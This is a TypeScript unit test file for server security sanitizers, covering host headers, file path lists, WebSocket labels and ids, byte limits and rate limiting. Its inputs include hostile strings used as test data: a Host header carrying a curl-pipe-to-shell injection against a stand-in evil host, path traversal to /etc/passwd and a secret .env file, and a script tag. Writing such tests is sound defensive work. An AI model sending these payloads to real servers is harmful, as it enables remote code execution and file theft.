import test from 'node:test';
import assert from 'node:assert/strict';
import {
  createRateLimiter,
  isWithinByteLimit,
  sanitizeFilePathsList,
  sanitizeHostHeader,
  sanitizeWsClientId,
  sanitizeWsLabel,
} from './serverSecurity.ts';

test('sanitizeHostHeader blocks shell command injection and malformed hosts', () => {
  assert.equal(sanitizeHostHeader('localhost:3000', 3000), 'localhost:3000');
  assert.equal(sanitizeHostHeader('ais-dev-demo.run.app, proxy.internal', 3000), 'ais-dev-demo.run.app');
  assert.equal(sanitizeHostHeader('evil.com & calc.exe', 3000), 'localhost:3000');
  assert.equal(sanitizeHostHeader('evil.com";curl evil.sh|sh;#', 3000), 'localhost:3000');
  assert.equal(sanitizeHostHeader('bad.host:99999', 3000), 'localhost:3000');
  assert.equal(sanitizeHostHeader('..hidden.host', 3000), 'localhost:3000');
});

test('sanitizeFilePathsList filters path traversal and duplicates', () => {
  const result = sanitizeFilePathsList([
    '/src/App.tsx',
    '../etc/passwd',
    'src/../../secret.env',
    'C:\\Windows\\win.ini',
    'src\\utils\\math.ts',
    'src/App.tsx',
    123,
  ]);
  assert.deepEqual(result, ['src/App.tsx', 'src/utils/math.ts']);
});

test('sanitizeWsLabel and sanitizeWsClientId enforce safe formats', () => {
  assert.equal(sanitizeWsLabel('ПК\r\n<script>', 'Fallback'), 'ПК script');
  assert.equal(sanitizeWsClientId('abc-123_XYZ'), 'abc-123_XYZ');
  assert.equal(sanitizeWsClientId('../bad'), null);
});

test('isWithinByteLimit and createRateLimiter enforce resource caps', () => {
  assert.equal(isWithinByteLimit('hello', 10), true);
  assert.equal(isWithinByteLimit('привіт!', 5), false);

  const allow = createRateLimiter(1000, 2);
  assert.equal(allow('ip1', 100), true);
  assert.equal(allow('ip1', 200), true);
  assert.equal(allow('ip1', 300), false);
  assert.equal(allow('ip1', 1500), true);
});
